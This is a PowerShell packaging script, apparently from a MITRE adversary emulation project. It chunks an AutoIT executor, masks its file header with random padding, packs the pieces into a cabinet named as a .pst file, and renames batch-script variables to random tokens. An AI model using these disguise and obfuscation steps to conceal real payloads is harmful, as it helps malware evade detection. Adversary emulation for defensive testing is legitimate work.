# ---------------------------------------------------------------------------
# packager.ps1 - Packages the AutoIT script and executor into file chunks
#                required by the NSIS installer. Also obfuscates the specified
#                batch script.

# Copyright 2020-2026 MITRE. Approved for public release. Document number 26-2680.
# Licensed under the Apache License, Version 2.0 (the 'License'); you may not use this file except in compliance with the License. You may obtain a copy of the License at

# http://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an 'AS IS' BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

# This project makes use of ATT&CK®
# ATT&CK Terms of Use - https://attack.mitre.org/resources/terms-of-use/ 

# Usage: powershell -file packager.ps1 -AutoItScript SCRIPT_FILE -AutoItExec AUTOIT_EXEC -BatchScript BATCH_SCRIPT -OutputDir OUTPUT_DIRECTORY

# --------------------------------------------------------------------------- 

<#
.Description

Packages the AutoIT script and executor into file chunks
required by the NSIS installer.
Also obfuscates the specified batch script.

.Parameter AutoItScript

AutoIT compiled script

.Parameter AutoItExec

AutoIT executor

.Parameter BatchScript
Batch script to obfuscate

.Parameter OutputDir

Output directory name

#>
Param(
    [Parameter(Mandatory=$true)][String]$AutoItScript,
    [Parameter(Mandatory=$true)][String]$AutoItExec,
    [Parameter(Mandatory=$true)][String]$BatchScript,
    [Parameter(Mandatory=$true)][String]$OutputDir
)

$LetterSet = (65..90) + (97..122);

# Generates random tokens to replace variables and function names
function RandomizeTokens([string]$InputText, [int]$MinTokenLen, [int]$MaxTokenLen, [string[]]$ToTokenize) {
    $curr = $InputText;
    $TokenSet = New-Object System.Collections.Generic.HashSet[string];
    $TokensToObf | %{
        $RandomTokenLength = $(Get-Random -Minimum $MinTokenLen -Maximum $MaxTokenLen);
        # Chance of name collision is small, but better safe than sorry
        do {
            $RandomToken = ($LetterSet | Get-Random -Count $RandomTokenLength | %{ [char]$_ }) -join '';
        } while ($TokenSet.Contains($RandomToken));
        $TokenSet.Add($RandomToken) | Out-Null;
        $curr = $curr.Replace("$_", "$RandomToken");
    };
    return $curr;
}

Write-Host "[Packager] Base output directory: $OutputDir";

$AutoItExecBytes = [System.IO.File]::ReadAllBytes("$AutoItExec");
$AutoItScriptBytes = [System.IO.File]::ReadAllBytes("$AutoItScript");
mkdir "$OutputDir" -force;
mkdir "$OutputDir\execchunks" -force;
mkdir "$OutputDir\autoitscriptchunks" -force;

Write-Host "[Packager] Chunking out AutoIT executor";

# Make array of filenames for AutoIT executor chunks
$ExecChunkNames = @('Knitting', 'Financial', 'Exposed', 'Medicine', 'Gain', 'Action', 'Capture', 'Falange', 'Tooling');

# Reserve first chunk for grep-based processing, skip first 2 bytes
$FirstChunkEnd = 100;
$FirstChunkFilePath = "$OutputDir\execchunks\Pepper";
[byte[]]$IgnoredData = (65..90) + (97..122) | Get-Random -Count 200;
Set-Content -Path "$FirstChunkFilePath" -Encoding byte -Value $IgnoredData;
Add-Content -Path "$FirstChunkFilePath" -Value "Tx";
$end = $FirstChunkEnd -1;
Add-Content -Path "$FirstChunkFilePath" -Encoding byte -Value $AutoItExecBytes[2..$end];

# Write remaining chunks as is according to filename array
$RemainingLength = $AutoItExecBytes.Length - $FirstChunkEnd;
$RemainingChunkSize = [Math]::Ceiling($RemainingLength / $ExecChunkNames.Count);
$chunkIndex = 0;
$ExecChunkNames | %{
    $start = $FirstChunkEnd + ($chunkIndex * $RemainingChunkSize);
    $end = $start + $RemainingChunkSize - 1;
    $ChunkFilePath = "$OutputDir\execchunks\$_";
    $ChunkBytes = $AutoItExecBytes[$start..$end];
    Set-Content -Path "$ChunkFilePath" -Encoding byte -Value $ChunkBytes;
    $chunkIndex = $chunkIndex + 1;
}

# Combine executor chunks into .cab file
Write-Host "[Packager] Compressing executor chunks into .cab file";
gci "$OutputDir\execchunks" -File | %{ $_.Fullname } | Set-Content "$OutputDir\execchunksfiles.txt" -encoding ascii;
makecab /D "CabinetName1=plane.pst" /D "DiskDirectoryTemplate=$OutputDir" /F "$OutputDir\execchunksfiles.txt";

# Chunk out $AutoItScript into .pst files
Write-Host "[Packager] Chunking out AutoIT script";
$ScriptChunkNames = @('Creates', 'Jogging', 'March', 'Oregano', 'Cheese', 'Binder', 'Polo');
$ScriptChunkSize = [Math]::Ceiling($AutoItScriptBytes.Length / $ScriptChunkNames.Count);
$chunkIndex = 0;
$ScriptChunkNames | %{
    $start = $chunkIndex * $ScriptChunkSize;
    $end = $start + $ScriptChunkSize - 1;
    $ChunkFilePath = "$OutputDir\autoitscriptchunks\$_.pst";
    $ChunkBytes = $AutoItScriptBytes[$start..$end];
    Set-Content -Path "$ChunkFilePath" -Encoding byte -Value $ChunkBytes;
    $chunkIndex = $chunkIndex + 1;
}

# Obfuscate batch script and save as truck.pst
Write-Host "[Packager] Obfuscating batch script $BatchScript";
$BatchScriptText = (Get-Content "$BatchScript" | ?{
    # Remove lines starting with :: comments
    -not $_.TrimStart().StartsWith("::")
}) -join "`r`n";

# Obfuscate variables and function names in batch script
$TokensToObf = @(
    "KaOnBF",
    "TASKWORD",
    "LISTWORD",
    "FINDWORD",
    "STRWORD",
    "FORWARDSLASHVAR",
    "BACKSLASHVAR",
    "IFLAGVAR",
    "PINGWORD",
    "NSWITCHVAR",
    "PINGCOUNT",
    "LOCALHOSTVAR",
    "STARTCOMMAND",
    "WAITWORD",
    "WAITFLAG",
    "EXTRACTWORD",
    "EXTRACTCOMMAND",
    "YFLAGVAR",
    "EFLAGVAR",
    "PSTEXTVAR",
    "PLANEWORD",
    "MKDIRCOMMAND",
    "DOUBLEDOTVAR",
    "CHDIRCOMMAND",
    "LLETTERVAR",
    "COMEXTVAR",
    "PARENTDIRVAR",
    "IMAGESWORD",
    "CHOICECOMMAND",
    "DFLAGVAR",
    "TFLAGVAR",
    "COPYFLAGS",
    "COPYCOMMAND",
    "VFLAGVAR"
);
$BatchScriptText = $(RandomizeTokens $BatchScriptText 4 7 $TokensToObf);

# Save obfuscated script
$ObfuscatedScriptPath = Join-Path "$OutputDir" "truck.pst";
$BatchScriptText | Out-File -Encoding Ascii -FilePath "$ObfuscatedScriptPath";
Write-Host "[Packager] Wrote obfuscated script to: $ObfuscatedScriptPath";